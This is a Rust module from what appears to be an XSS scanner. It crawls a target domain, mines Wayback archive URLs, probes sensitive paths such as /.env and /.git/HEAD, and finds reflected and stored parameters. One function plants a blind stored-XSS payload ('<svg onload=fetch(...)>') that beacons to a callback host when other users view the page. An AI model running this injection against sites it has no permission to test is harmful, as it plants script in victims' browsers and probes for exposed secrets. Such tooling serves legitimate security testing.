//! `domain` command support: give one domain/URL, fetch ALL URLs
//! (deep crawl + robots/sitemap + JS mining + built-in common paths +
//! Wayback CDX archive + parameter discovery), dedupe, then test every
//! param'd URL + form + DOM surface.

use serde::Serialize;
use std::collections::BTreeSet;
use url::Url;

#[derive(Serialize, Default, Clone)]
pub struct DomainReport {
    pub target: String,
    pub discovered_urls: usize,
    pub crawled_pages: usize,
    pub rendered_pages: usize,
    pub forms_found: usize,
    pub js_endpoints: usize,
    pub wayback_urls: usize,
    /// Archived URLs dropped by the live pre-check (404/410/unreachable)
    #[serde(default)]
    pub wayback_dead_filtered: usize,
    pub common_paths_found: Vec<String>,
    pub params_discovered: Vec<String>,
    pub scan_targets: usize,
    pub post_form_targets: usize,
    pub stored_check_pages: Vec<String>,
    /// File the discovered URLs were saved to (--urls-out), if written
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub urls_file: Option<String>,
    /// How many deduped URLs were written to `urls_file`
    #[serde(default)]
    pub urls_saved: usize,
    /// True when --urls-only: fetched + saved, nothing scanned
    #[serde(default)]
    pub urls_only: bool,
    pub notes: Vec<String>,
}

/// Common paths probed on the target origin (only non-404 kept).
pub const COMMON_PATHS: &[&str] = &[
    "/", "/search", "/login", "/register", "/signup", "/admin", "/admin/login",
    "/dashboard", "/profile", "/account", "/settings", "/users", "/user",
    "/comments", "/comment", "/guestbook", "/feedback", "/contact", "/about",
    "/blog", "/posts", "/post", "/articles", "/news", "/products", "/product",
    "/shop", "/cart", "/checkout", "/orders", "/category", "/categories",
    "/tags", "/archive", "/forum", "/topics", "/messages", "/inbox",
    "/notifications", "/upload", "/files", "/download", "/api", "/api/docs",
    "/swagger", "/graphql", "/wp-admin", "/wp-login.php", "/phpmyadmin",
    "/.git/HEAD", "/robots.txt", "/sitemap.xml", "/.env", "/backup",
    "/test", "/demo", "/dev", "/staging", "/old", "/new", "/home", "/index",
    "/index.php", "/main", "/welcome", "/help", "/faq", "/support", "/ticket",
    "/tickets", "/review", "/reviews", "/rating", "/vote", "/poll", "/survey",
    "/subscribe", "/newsletter", "/forgot-password", "/reset-password",
    "/verify", "/confirm", "/activate", "/edit", "/create", "/add", "/view",
    "/detail", "/details", "/item", "/page", "/list", "/all", "/manage",
    "/panel", "/console", "/internal", "/private", "/members", "/member",
];

/// Common parameter names tried during parameter discovery.
pub const COMMON_PARAMS: &[&str] = &[
    "q", "query", "search", "keyword", "term", "name", "id", "user", "username",
    "email", "page", "p", "cat", "category", "tag", "sort", "order", "filter",
    "type", "view", "action", "file", "path", "url", "redirect", "next",
    "return", "ref", "callback", "lang", "locale", "title", "text", "msg",
    "message", "comment", "content", "desc", "description", "input", "data",
    "value", "key", "code", "token", "debug", "test", "format", "output",
];

/// Listing/admin-looking pages from a crawl: where stored payloads would
/// render for other viewers. Used for stored-XSS auto-discovery.
pub fn stored_candidate_pages(urls: &[String], cap: usize) -> Vec<String> {
    const KEYS: &[&str] = &[
        "admin", "dashboard", "manage", "panel", "list", "comments", "comment",
        "guestbook", "feedback", "users", "posts", "articles", "reviews",
        "tickets", "messages", "inbox", "profile", "view", "all", "moderate",
    ];
    let mut out: Vec<String> = Vec::new();
    for u in urls {
        let Ok(parsed) = Url::parse(u) else { continue };
        let path = parsed.path().to_ascii_lowercase();
        if KEYS.iter().any(|k| path.contains(k)) && !out.contains(u) {
            out.push(u.clone());
            if out.len() >= cap { break; }
        }
    }
    out
}

/// Check pages for a stored-XSS re-fetch. Default: listing/admin-
/// looking pages only (cap 10). `--stored-all-pages`: every discovered
/// page (sitemap-wide -- the crawl pool already includes robots/
/// sitemap seeds), deduped, static assets excluded, no cap.
pub fn stored_check_pages(urls: &[String], all_pages: bool) -> Vec<String> {
    if !all_pages {
        return stored_candidate_pages(urls, 10);
    }
    let mut out: Vec<String> = Vec::new();
    for u in urls {
        if let Ok(parsed) = Url::parse(u) {
            if is_static_asset(&parsed) { continue; }
            if matches!(parsed.scheme(), "http" | "https") && !out.contains(u) {
                out.push(u.clone());
            }
        }
    }
    out
}

/// Normalize user input: bare domain gets https://, bare host:port http://.
pub fn normalize_target(input: &str) -> Result<Url, String> {
    let input = input.trim().trim_end_matches('/');
    if input.starts_with("http://") || input.starts_with("https://") {
        return Url::parse(input).map_err(|e| format!("bad URL: {e}"));
    }
    // localhost / IP:port / *.local -> http, public domain -> https
    let host = input.split('/').next().unwrap_or(input);
    let is_local = host.starts_with("localhost") || host.starts_with("127.")
        || host.starts_with("192.168.") || host.starts_with("10.")
        || host.contains(':') || !host.contains('.');
    let scheme = if is_local { "http" } else { "https" };
    Url::parse(&format!("{scheme}://{input}")).map_err(|e| format!("bad domain/URL: {e}"))
}

fn is_local_host(host: &str) -> bool {
    host == "localhost" || host.starts_with("127.") || host.starts_with("192.168.")
        || host.starts_with("10.") || host.starts_with("172.16.") || !host.contains('.')
}

/// Fetch archived URLs for the domain from the Wayback CDX API.
/// Returns (urls, note). Local/private hosts are skipped (no archive).
pub async fn wayback_urls(
    client: &reqwest::Client,
    start: &Url,
    include_subdomains: bool,
    limit: usize,
    rate_limiter: &Option<std::sync::Arc<crate::ratelimit::RateLimiter>>,
) -> (Vec<String>, Option<String>) {
    let host = start.host_str().unwrap_or("");
    if is_local_host(host) {
        return (Vec::new(), Some("wayback skipped: local/private host has no archive".into()));
    }
    let root = crate::crawler::root_host(host);
    let pattern = if include_subdomains {
        format!("*.{root}/*")
    } else {
        format!("{host}/*")
    };
    let cdx = format!(
        "https://web.archive.org/cdx/search/cdx?url={}&output=text&fl=original&collapse=urlkey&limit={}",
        urlencoding(&pattern), limit);
    if let Some(rl) = rate_limiter { rl.wait().await; }
    let resp = client.get(&cdx)
        .timeout(std::time::Duration::from_secs(30))
        .send().await;
    match resp {
        Ok(r) if r.status().is_success() => {
            let body = r.text().await.unwrap_or_default();
            let mut out = BTreeSet::new();
            for line in body.lines() {
                let line = line.trim();
                if let Ok(u) = Url::parse(line) {
                    if crate::crawler::in_scope(&u, root, include_subdomains)
                        || u.host_str() == Some(host)
                    {
                        let mut u = u;
                        u.set_fragment(None);
                        out.insert(u.to_string());
                    }
                }
            }
            (out.into_iter().collect(), None)
        }
        Ok(r) => (Vec::new(), Some(format!("wayback CDX returned HTTP {}", r.status()))),
        Err(e) => (Vec::new(), Some(format!("wayback CDX failed: {e}"))),
    }
}

fn urlencoding(s: &str) -> String {
    s.bytes().map(|b| match b {
        b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => (b as char).to_string(),
        _ => format!("%{b:02X}"),
    }).collect()
}

/// Canonical dedupe key: scheme+host+path+sorted param names (values
/// ignored, so ?q=a and ?q=b are one scan target).
pub fn dedupe_key(u: &Url) -> String {
    let mut params: Vec<String> = u.query_pairs().map(|(k, _)| k.into_owned()).collect();
    params.sort();
    params.dedup();
    format!("{}://{}{}?{}", u.scheme(), u.authority(), u.path(), params.join("&"))
}

pub fn dedupe_urls(urls: impl IntoIterator<Item = String>) -> Vec<String> {
    let mut seen = BTreeSet::new();
    let mut out = Vec::new();
    for u in urls {
        if let Ok(parsed) = Url::parse(&u) {
            if seen.insert(dedupe_key(&parsed)) {
                out.push(u);
            }
        }
    }
    out
}

const STATIC_EXT: &[&str] = &[
    ".css", ".js", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico", ".woff",
    ".woff2", ".ttf", ".eot", ".pdf", ".zip", ".gz", ".mp4", ".mp3", ".webp",
    ".avif", ".map", ".txt", ".xml", ".json",
];

pub fn is_static_asset(u: &Url) -> bool {
    let path = u.path().to_ascii_lowercase();
    STATIC_EXT.iter().any(|e| path.ends_with(e))
}

/// Probe built-in common paths on the origin; keep those that do not 404.
/// Returns found URLs. Concurrent, rate-limited via the fetcher.
pub async fn probe_common_paths(
    fetcher: &crate::crawler::Fetcher<'_>,
    start: &Url,
) -> Vec<String> {
    let origin = format!("{}://{}", start.scheme(), start.authority());
    let mut set = tokio::task::JoinSet::new();
    for path in COMMON_PATHS {
        let Ok(u) = Url::parse(&format!("{origin}{path}")) else { continue };
        let client = fetcher.client.clone();
        let cookie = fetcher.cookie.map(|s| s.to_string());
        let headers: Vec<String> = fetcher.headers.to_vec();
        let rate_limiter = fetcher.rate_limiter.clone();
        set.spawn(async move {
            let f = crate::crawler::Fetcher {
                client: &client, cookie: cookie.as_deref(), headers: &headers, rate_limiter };
            let code = f.get(&u).await.map(|(c, _, _)| c);
            (u.to_string(), code)
        });
    }
    let mut found = Vec::new();
    while let Some(j) = set.join_next().await {
        if let Ok((url, Some(code))) = j {
            if code != 404 && code != 410 {
                found.push(url);
            }
        }
    }
    found.sort();
    found
}

/// Parameter discovery: one request per unique path carrying every
/// common param with a distinct marker value; params whose marker
/// reflects become scan targets (path?param=test). Returns
/// (target URLs, "path?param" descriptions).
pub async fn discover_params(
    fetcher: &crate::crawler::Fetcher<'_>,
    page_urls: &[String],
    max_paths: usize,
) -> (Vec<String>, Vec<String>) {
    let mut paths: Vec<Url> = Vec::new();
    let mut seen_paths = BTreeSet::new();
    for u in page_urls {
        if let Ok(parsed) = Url::parse(u) {
            if is_static_asset(&parsed) { continue; }
            let key = format!("{}://{}{}", parsed.scheme(), parsed.authority(), parsed.path());
            if seen_paths.insert(key) {
                let mut bare = parsed.clone();
                bare.set_query(None);
                bare.set_fragment(None);
                paths.push(bare);
                if paths.len() >= max_paths { break; }
            }
        }
    }
    let mut set = tokio::task::JoinSet::new();
    for base in paths {
        let client = fetcher.client.clone();
        let cookie = fetcher.cookie.map(|s| s.to_string());
        let headers: Vec<String> = fetcher.headers.to_vec();
        let rate_limiter = fetcher.rate_limiter.clone();
        set.spawn(async move {
            let markers: Vec<(String, String)> = COMMON_PARAMS.iter()
                .map(|p| (p.to_string(), format!("xssferretpd{}", crate::payloads::random_marker(8))))
                .collect();
            let mut probe = base.clone();
            probe.query_pairs_mut().extend_pairs(markers.iter().map(|(k, v)| (k.as_str(), v.as_str())));
            let f = crate::crawler::Fetcher {
                client: &client, cookie: cookie.as_deref(), headers: &headers, rate_limiter };
            let body = f.get(&probe).await.map(|(_, b, _)| b).unwrap_or_default();
            let mut hits = Vec::new();
            for (param, marker) in &markers {
                if body.contains(marker.as_str()) {
                    let mut target = base.clone();
                    target.query_pairs_mut().append_pair(param, "test");
                    hits.push((target.to_string(), format!("{}?{}", base.path(), param)));
                }
            }
            hits
        });
    }
    let mut targets = Vec::new();
    let mut found = Vec::new();
    while let Some(j) = set.join_next().await {
        if let Ok(hits) = j {
            for (t, d) in hits {
                targets.push(t);
                found.push(d);
            }
        }
    }
    targets.sort();
    found.sort();
    (targets, found)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn normalize_and_dedupe() {
        assert_eq!(normalize_target("example.com").unwrap().as_str(), "https://example.com/");
        assert_eq!(normalize_target("127.0.0.1:8000").unwrap().as_str(), "http://127.0.0.1:8000/");
        assert_eq!(normalize_target("localhost:3000/app").unwrap().as_str(), "http://localhost:3000/app");
        let d = dedupe_urls(vec![
            "https://e.com/s?q=a".into(), "https://e.com/s?q=b".into(),
            "https://e.com/s?q=a&page=2".into(), "https://e.com/other".into()]);
        assert_eq!(d.len(), 3, "{d:?}");
    }
    #[test]
    fn stored_all_pages_is_sitemap_wide() {
        let urls: Vec<String> = (0..50)
            .map(|i| format!("https://e.com/page{i}"))
            .chain(["https://e.com/app.js".into(), "https://e.com/page0".into()])
            .collect();
        let all = stored_check_pages(&urls, true);
        assert_eq!(all.len(), 50, "{all:?}"); // deduped, .js excluded
        assert!(stored_check_pages(&urls, false).len() <= 10);
    }
    #[test]
    fn stored_candidates() {
        let urls = vec!["https://e.com/admin/users".into(), "https://e.com/about".into(),
            "https://e.com/comments".into()];
        let c = stored_candidate_pages(&urls, 10);
        assert_eq!(c.len(), 2, "{c:?}");
    }
}


/// Live pre-check for Wayback seeds: HEAD (GET fallback on 405/501)
/// the first `limit` URLs (param'd ones first -- they matter most),
/// drop 404/410/unreachable so dead archive URLs don't waste crawl
/// budget. URLs beyond `limit` are kept unchecked. Returns
/// (kept, dead_count).
pub async fn filter_live_urls(
    fetcher: &crate::crawler::Fetcher<'_>,
    urls: Vec<String>,
    limit: usize,
) -> (Vec<String>, usize) {
    filter_live_urls_concurrent(fetcher, urls, limit, 20).await
}

/// Like `filter_live_urls` with explicit bounded concurrency.
/// `limit == usize::MAX` checks every URL (the domain default).
pub async fn filter_live_urls_concurrent(
    fetcher: &crate::crawler::Fetcher<'_>,
    urls: Vec<String>,
    limit: usize,
    concurrency: usize,
) -> (Vec<String>, usize) {
    if limit == 0 || urls.is_empty() {
        return (urls, 0);
    }
    // param'd URLs first, stable within groups
    let mut ordered = urls;
    ordered.sort_by_key(|u| if u.contains('?') { 0 } else { 1 });
    let (check, rest) = if ordered.len() > limit {
        let rest = ordered.split_off(limit);
        (ordered, rest)
    } else {
        (ordered, Vec::new())
    };
    // bounded concurrency so --wayback-check-all (thousands of URLs)
    // does not spawn thousands of simultaneous connections; the
    // rate limiter still gates every request on top of this
    let sem = std::sync::Arc::new(tokio::sync::Semaphore::new(concurrency.max(1)));
    let mut set = tokio::task::JoinSet::new();
    for (i, u) in check.iter().enumerate() {
        let client = fetcher.client.clone();
        let cookie = fetcher.cookie.map(|s| s.to_string());
        let headers: Vec<String> = fetcher.headers.to_vec();
        let rate_limiter = fetcher.rate_limiter.clone();
        let sem = sem.clone();
        let u = u.clone();
        set.spawn(async move {
            let _permit = sem.acquire_owned().await.ok();
            let f = crate::crawler::Fetcher {
                client: &client, cookie: cookie.as_deref(), headers: &headers, rate_limiter };
            let alive = match Url::parse(&u) {
                Ok(parsed) => match f.head_status(&parsed).await {
                    Some(405) | Some(501) | None => {
                        // HEAD rejected/failed: confirm with GET
                        matches!(f.get(&parsed).await, Some((c, _, _)) if c != 404 && c != 410)
                    }
                    Some(c) => c != 404 && c != 410,
                },
                Err(_) => false,
            };
            (i, alive)
        });
    }
    let mut alive_flags = vec![false; check.len()];
    while let Some(j) = set.join_next().await {
        if let Ok((i, alive)) = j {
            alive_flags[i] = alive;
        }
    }
    let mut kept: Vec<String> = Vec::new();
    let mut dead = 0usize;
    for (u, alive) in check.into_iter().zip(alive_flags) {
        if alive {
            kept.push(u);
        } else {
            dead += 1;
        }
    }
    kept.extend(rest);
    (kept, dead)
}

/// Non-reflecting parameter discovery via stored/blind markers.
/// Reflection discovery misses params that are stored and rendered
/// later (or only fire in an admin view). Here each path gets ONE
/// request carrying every common param with a distinct marker
/// payload; afterwards the check pages (listing/admin + the path
/// itself) are re-fetched and any marker found proves that param is
/// stored. With a blind callback, each marker payload also beacons
/// `{callback}/{marker}` -- those params become candidates (the
/// callback hit, if any, confirms them out-of-band).
/// Returns (target URLs, "path?param (stored|blind-candidate)").
pub async fn discover_params_stored(
    fetcher: &crate::crawler::Fetcher<'_>,
    page_urls: &[String],
    check_urls: &[String],
    max_paths: usize,
    blind: Option<&str>,
) -> (Vec<String>, Vec<String>) {
    let mut paths: Vec<Url> = Vec::new();
    let mut seen_paths = BTreeSet::new();
    for u in page_urls {
        if let Ok(parsed) = Url::parse(u) {
            if is_static_asset(&parsed) { continue; }
            let key = format!("{}://{}{}", parsed.scheme(), parsed.authority(), parsed.path());
            if seen_paths.insert(key) {
                let mut bare = parsed.clone();
                bare.set_query(None);
                bare.set_fragment(None);
                paths.push(bare);
                if paths.len() >= max_paths { break; }
            }
        }
    }
    if paths.is_empty() {
        return (Vec::new(), Vec::new());
    }
    // Inject: one request per path, distinct marker per param.
    // (base, param, marker)
    let mut injected: Vec<(Url, String, String)> = Vec::new();
    let mut set = tokio::task::JoinSet::new();
    for base in &paths {
        let markers: Vec<(String, String)> = COMMON_PARAMS.iter()
            .map(|p| (p.to_string(), format!("xssferretpd{}", crate::payloads::random_marker(10))))
            .collect();
        for (param, marker) in &markers {
            injected.push((base.clone(), param.clone(), marker.clone()));
        }
        let mut probe = base.clone();
        probe.query_pairs_mut().extend_pairs(markers.iter().map(|(k, marker)| {
            let value = match blind {
                Some(cb) => format!(
                    "{marker}<svg onload=fetch('{}/{marker}')>",
                    cb.trim_end_matches('/')),
                None => marker.clone(),
            };
            (k.as_str(), value)
        }).collect::<Vec<_>>().iter().map(|(k, v)| (*k, v.as_str())));
        let client = fetcher.client.clone();
        let cookie = fetcher.cookie.map(|s| s.to_string());
        let headers: Vec<String> = fetcher.headers.to_vec();
        let rate_limiter = fetcher.rate_limiter.clone();
        set.spawn(async move {
            let f = crate::crawler::Fetcher {
                client: &client, cookie: cookie.as_deref(), headers: &headers, rate_limiter };
            let _ = f.get(&probe).await;
        });
    }
    while set.join_next().await.is_some() {}

    // Re-fetch check pages + each injected path; look for markers.
    let mut check: Vec<Url> = Vec::new();
    for u in check_urls {
        if let Ok(parsed) = Url::parse(u) {
            if !check.contains(&parsed) { check.push(parsed); }
        }
    }
    for base in &paths {
        if !check.contains(base) { check.push(base.clone()); }
    }
    let mut bodies = String::new();
    let mut set = tokio::task::JoinSet::new();
    for u in check {
        let client = fetcher.client.clone();
        let cookie = fetcher.cookie.map(|s| s.to_string());
        let headers: Vec<String> = fetcher.headers.to_vec();
        let rate_limiter = fetcher.rate_limiter.clone();
        set.spawn(async move {
            let f = crate::crawler::Fetcher {
                client: &client, cookie: cookie.as_deref(), headers: &headers, rate_limiter };
            f.get(&u).await.map(|(_, b, _)| b).unwrap_or_default()
        });
    }
    while let Some(j) = set.join_next().await {
        if let Ok(b) = j {
            bodies.push_str(&b);
            bodies.push('\n');
        }
    }

    let mut targets = Vec::new();
    let mut found = Vec::new();
    for (base, param, marker) in &injected {
        if bodies.contains(marker.as_str()) {
            let mut target = base.clone();
            target.query_pairs_mut().append_pair(param, "test");
            let t = target.to_string();
            if !targets.contains(&t) {
                targets.push(t);
                found.push(format!("{}?{} (stored)", base.path(), param));
            }
        } else if blind.is_some() {
            // No local proof, but a beacon payload was planted: keep
            // the param as a candidate target for the normal scan.
            let mut target = base.clone();
            target.query_pairs_mut().append_pair(param, "test");
            let t = target.to_string();
            if !targets.contains(&t) {
                targets.push(t);
                found.push(format!("{}?{} (blind-candidate)", base.path(), param));
            }
        }
    }
    targets.sort();
    found.sort();
    (targets, found)
}

#[cfg(test)]
mod live_filter_tests {
    use super::*;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    #[tokio::test]
    async fn wayback_dead_urls_filtered() {
        // tiny local server: /alive -> 200, everything else -> 404,
        // HEAD supported. No external network.
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else { break };
                tokio::spawn(async move {
                    let mut buf = [0u8; 2048];
                    let n = sock.read(&mut buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]).to_string();
                    let code = if req.contains("/alive") { "200 OK" } else { "404 Not Found" };
                    let _ = sock.write_all(
                        format!("HTTP/1.1 {code}\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
                            .as_bytes()).await;
                });
            }
        });
        let client = reqwest::Client::new();
        let fetcher = crate::crawler::Fetcher {
            client: &client, cookie: None, headers: &[], rate_limiter: None };
        let urls = vec![
            format!("http://127.0.0.1:{port}/dead1"),
            format!("http://127.0.0.1:{port}/alive?q=1"),
            format!("http://127.0.0.1:{port}/dead2?x=1"),
        ];
        let (kept, dead) = filter_live_urls(&fetcher, urls, 10).await;
        assert_eq!(dead, 2, "{kept:?}");
        assert_eq!(kept.len(), 1);
        assert!(kept[0].contains("/alive"));
        // limit 0 = no checking
        let (kept2, dead2) = filter_live_urls(
            &fetcher, vec![format!("http://127.0.0.1:{port}/dead")], 0).await;
        assert_eq!((kept2.len(), dead2), (1, 0));
    }
}
